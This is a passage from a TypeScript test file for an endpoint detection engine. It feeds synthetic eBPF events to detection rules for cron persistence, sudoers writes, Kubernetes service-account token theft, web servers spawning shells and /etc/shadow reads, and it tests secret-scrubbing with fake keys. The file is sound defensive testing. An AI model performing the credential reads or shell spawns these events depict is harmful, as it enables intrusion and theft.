        uid: 0,
        comm: 'sh',
        target_path: '/etc/cron.d/numeric-flag-test',
        flags: mask,
      });
      expect(ev?.event_kind).toBe('file_access');
      expect(ev?.flags).toContain(expectedFlag);
      const dets = ev ? evaluateEdrEvents([ev]) : [];
      expect(dets.some((d) => d.rule_id === 'edr:persistence_cron_or_systemd')).toBe(true);
    }

    // Read-only open (O_RDONLY=0x0 and O_RDONLY|O_CLOEXEC=0x80000) must NOT trigger write rules
    for (const roMask of [0x0, 0x80000]) {
      const roEv = normalizePanoptesEbpfEvent({
        producer: 'panoptes_ebpf',
        kind: 2,
        host: 'prod-web-01.northwind.example',
        observed_at: '2026-12-28T10:00:02Z',
        pid: 4102,
        ppid: 1,
        uid: 0,
        comm: 'cat',
        syscall: 'openat',
        target_path: '/etc/cron.d/daily',
        flags: roMask,
      });
      expect(roEv?.flags).toEqual(['O_RDONLY']);
      expect(roEv ? evaluateEdrEvents([roEv]) : []).toEqual([]);
    }

    // Direct EdrEventInput with numeric raw_flags in attrs on file_access also triggers write detection
    const directRawFlagEv = makeEvent({
      event_kind: 'file_access',
      comm: 'python3',
      target_path: '/etc/sudoers',
      attrs: { raw_flags: 0x2 },
    });
    expect(
      evaluateEdrEvents([directRawFlagEv]).some(
        (d) => d.rule_id === 'edr:privilege_escalation_uid0'
      )
    ).toBe(true);

    // Non-file-open numeric flags (BPF cmd=5, BPF cmd=1, io_uring entries=64=0x40, userfaultfd flags=1)
    // must stay strictly separate from Linux file-open bitmasks
    const bpfMapLookup = normalizePanoptesEbpfEvent({
      producer: 'panoptes_ebpf',
      event_kind: 'bpf_load',
      host: 'prod-web-01.northwind.example',
      observed_at: '2026-12-28T10:00:03Z',
      pid: 4103,
      uid: 0,
      comm: 'metrics_collector',
      syscall: 'bpf',
      flags: 1,
    });
    expect(bpfMapLookup?.flags).toBeUndefined();
    expect(bpfMapLookup?.attrs?.bpf_cmd).toBe(1);
    expect(bpfMapLookup ? evaluateEdrEvents([bpfMapLookup]) : []).toEqual([]);

    const bpfProgLoad = normalizePanoptesEbpfEvent({
      producer: 'panoptes_ebpf',
      event_kind: 'bpf_load',
      host: 'prod-web-01.northwind.example',
      observed_at: '2026-12-28T10:00:04Z',
      pid: 4104,
      uid: 0,
      comm: 'rogue_loader',
      syscall: 'bpf',
      flags: 5,
    });
    expect(bpfProgLoad?.flags).toEqual(['BPF_PROG_LOAD']);
    expect(bpfProgLoad?.flags).not.toContain('O_WRONLY');

    const ioUringEv = normalizePanoptesEbpfEvent({
      producer: 'panoptes_ebpf',
      event_kind: 'io_uring_setup',
      host: 'prod-web-01.northwind.example',
      observed_at: '2026-12-28T10:00:05Z',
      pid: 4105,
      uid: 999,
      comm: 'postgres',
      syscall: 'io_uring_setup',
      flags: 0x40, // 64 ring entries, NOT O_CREAT
    });
    expect(ioUringEv?.flags).toBeUndefined();
    expect(ioUringEv?.attrs?.entries).toBe(64);
    expect(ioUringEv ? evaluateEdrEvents([ioUringEv]) : []).toEqual([]);
  });

  it('evaluates EDR events against time-valid process-instance lineage across PID reuse', () => {
    const events: EdrEventInput[] = [
      // T+0s: PID 500 is benign cron (uid 0)
      makeEvent({
        event_kind: 'process_exec',
        pid: 500,
        ppid: 1,
        uid: 0,
        comm: 'cron',
        exe: '/usr/sbin/cron',
        observed_at: '2026-12-28T10:00:00.000Z',
        attrs: { process_instance_id: 'cron-500-inst1' },
      }),
      // T+1s: PID 600 is a routine shell spawned by cron (uid 0) -> MUST NOT look like nginx -> sh
      makeEvent({
        event_kind: 'process_exec',
        pid: 600,
        ppid: 500,
        uid: 0,
        comm: 'sh',
        exe: '/bin/sh',
        cmdline: 'sh -c /usr/local/bin/logrotate-check',
        observed_at: '2026-12-28T10:00:01.000Z',
        attrs: { process_instance_id: 'sh-600-inst1' },
      }),
      // T+300s: PID 500 exits and is later reused by nginx (uid 33)
      makeEvent({
        event_kind: 'process_exec',
        pid: 500,
        ppid: 1,
        uid: 33,
        comm: 'nginx',
        exe: '/usr/sbin/nginx',
        observed_at: '2026-12-28T10:05:00.000Z',
        attrs: { process_instance_id: 'nginx-500-inst2' },
      }),
    ];

    // Later PID 500 reuse by nginx must NOT taint earlier cron -> sh event or trigger priv-esc
    const earlyOnly = evaluateEdrEvents(events);
    expect(earlyOnly.some((d) => d.rule_id === 'edr:web_or_db_spawns_shell')).toBe(false);
    expect(earlyOnly.some((d) => d.rule_id === 'edr:privilege_escalation_uid0')).toBe(false);

    // Continuing: PID 600 (original cron child) accesses a K8s SA token at T+305s -> keeps cron -> sh lineage,
    // while PID 700 spawned by reused PID 500 (nginx) at T+310s gets nginx -> bash lineage!
    const extended: EdrEventInput[] = [
      ...events,
      makeEvent({
        event_kind: 'file_access',
        pid: 600,
        ppid: 500,
        uid: 0,
        comm: 'sh',
        target_path: '/var/run/secrets/kubernetes.io/serviceaccount/token',
        observed_at: '2026-12-28T10:05:05.000Z',
        attrs: { process_instance_id: 'sh-600-inst1' },
      }),
      makeEvent({
        event_kind: 'process_exec',
        pid: 700,
        ppid: 500,
        uid: 33,
        comm: 'bash',
        exe: '/bin/bash',
        cmdline: 'bash -c id',
        observed_at: '2026-12-28T10:05:10.000Z',
      }),
    ];

    const detections = evaluateEdrEvents(extended);
    const tokenDet = detections.find((d) => d.rule_id === 'edr:k8s_serviceaccount_token_theft');
    expect(tokenDet).toBeDefined();
    expect(tokenDet?.process_chain_text).toBe('cron -> sh');
    expect(tokenDet?.waf_mitigation_hint).toBeNull();

    const webShellDet = detections.find((d) => d.rule_id === 'edr:web_or_db_spawns_shell');
    expect(webShellDet).toBeDefined();
    expect(webShellDet?.process_chain_text).toBe('nginx -> bash');
    expect(webShellDet?.runtime_evidence.pid).toBe(700);
  });

  it('scopes detection fingerprints to collectorScope while preserving legacy unscoped fingerprints and supports context-only lineage seeds', () => {
    const parentExec = makeEvent({
      event_kind: 'process_exec',
      pid: 100,
      ppid: 1,
      uid: 1000,
      comm: 'node',
      exe: '/usr/bin/node',
      cmdline: 'node server.js',
      observed_at: '2026-12-28T10:00:00.000Z',
    });
    const childShell = makeEvent({
      event_kind: 'process_exec',
      pid: 205,
      ppid: 100,
      uid: 1000,
      comm: 'sh',
      exe: '/bin/sh',
      cmdline: 'sh -c id',
      observed_at: '2026-12-28T10:00:05.000Z',
    });

    // Backward-compatible unscoped fingerprint when collectorScope is omitted
    const unscoped = evaluateEdrEvents([parentExec, childShell]);
    const scopedA = evaluateEdrEvents([parentExec, childShell], { collectorScope: 'collector-a' });
    const scopedB = evaluateEdrEvents([parentExec, childShell], { collectorScope: 'collector-b' });

    const detUnscoped = unscoped.find((d) => d.rule_id === 'edr:web_or_db_spawns_shell');
    const detA = scopedA.find((d) => d.rule_id === 'edr:web_or_db_spawns_shell');
    const detB = scopedB.find((d) => d.rule_id === 'edr:web_or_db_spawns_shell');
    expect(detUnscoped).toBeDefined();
    expect(detA).toBeDefined();
    expect(detB).toBeDefined();
    expect(detA?.fingerprint).not.toBe(detB?.fingerprint);
    expect(detA?.fingerprint).not.toBe(detUnscoped?.fingerprint);
    expect(detUnscoped?.fingerprint).toBe(
      computeEdrDetectionFingerprint({
        rule_id: 'edr:web_or_db_spawns_shell',
        host: childShell.host,
        anchor: 'node->sh',
      })
    );
    expect(detA?.fingerprint).toBe(
      computeEdrDetectionFingerprint({
        rule_id: 'edr:web_or_db_spawns_shell',
        host: childShell.host,
        anchor: 'node->sh',
        collectorScope: 'COLLECTOR-A',
      })
    );

    // Cross-batch lineage reconstruction via lineageContextEvents emits detections ONLY for primary events
    const suspiciousHistory = makeEvent({
      event_kind: 'file_access',
      pid: 100,
      ppid: 1,
      uid: 1000,
      comm: 'node',
      target_path: '/etc/shadow',
      observed_at: '2026-12-28T10:00:02.000Z',
    });
    const splitDets = evaluateEdrEvents([childShell], {
      collectorScope: 'collector-a',
      lineageContextEvents: [parentExec, suspiciousHistory],
    });
    expect(splitDets.map((d) => d.rule_id)).toEqual(['edr:web_or_db_spawns_shell']);
    expect(splitDets[0]?.process_chain_text).toBe('node -> sh');
    expect(splitDets[0]?.fingerprint).toBe(detA?.fingerprint);
    expect(splitDets[0]?.event_count).toBe(1);
  });

  it('never crashes on fuzzed arbitrary payloads and runs secret scrubbing in linear time', () => {
    void fc.assert(
      fc.property(fc.anything(), (payload) => {
        const res = normalizeEdrEvent(payload);
        expect(typeof res.ok).toBe('boolean');
        const ebpf = normalizePanoptesEbpfEvent(payload);
        expect(ebpf === null || typeof ebpf.raw_digest === 'string').toBe(true);
      }),
      { numRuns: 200, seed: 20261228 }
    );

    const fakePem = [
      '-----BEGIN ',
      'RSA PRIVATE KEY-----\nabc\n-----END ',
      'RSA PRIVATE KEY-----',
    ].join('');
    expect(scrubTelemetrySecrets(fakePem)).toBe('[redacted-pem-key]');
    expect(scrubTelemetrySecrets('Authorization: Basic dXNlcjpwYXNzMTIzNDU2')).not.toContain(
      'dXNlcjpwYXNzMTIzNDU2'
    );
    const dynJwt = [
      ['eyJ', 'hbGciOiJIUzI1NiJ9'].join(''),
      ['eyJ', 'zdWIiOiIxMjM0NTY3ODkwIn0'].join(''),
      'sig12345',
    ].join('.');
    expect(scrubTelemetrySecrets(`jwt=${dynJwt}`)).not.toContain('hbGciOiJIUzI1NiJ9');
    expect(scrubTelemetrySecrets(`prefix ${dynJwt} suffix`)).toBe('prefix [redacted] suffix');

    // Rejected eyJ followed by a real API key must still redact the API key
    const dynKey = ['sk', 'live', 'abcdef1234567890'].join('_');
    const mixed = `eyJ-${dynKey}`;
    expect(scrubTelemetrySecrets(mixed)).toBe('eyJ-[redacted]');

    const hostile = 'authorization=' + 'a'.repeat(50_000) + ' bearer ' + 'b'.repeat(50_000);
    const { result: scrubbed, ms: elapsedMs } = fastestScrub(hostile);
    expect(scrubbed).toContain('[redacted]');
    expect(scrubbed).not.toContain('a'.repeat(50));
    expect(elapsedMs).toBeLessThan(100);

    // Linear-time O(n) regression test: thousands of repeated eyJ substrings without dots
    const repeatedEyJ = Array.from({ length: 10_000 }, () => 'eyJ').join('-');
    const { result: jwtResult, ms: jwtElapsedMs } = fastestScrub(repeatedEyJ);
    expect(jwtResult).toBe(repeatedEyJ);
    expect(jwtElapsedMs).toBeLessThan(100);
  });
});
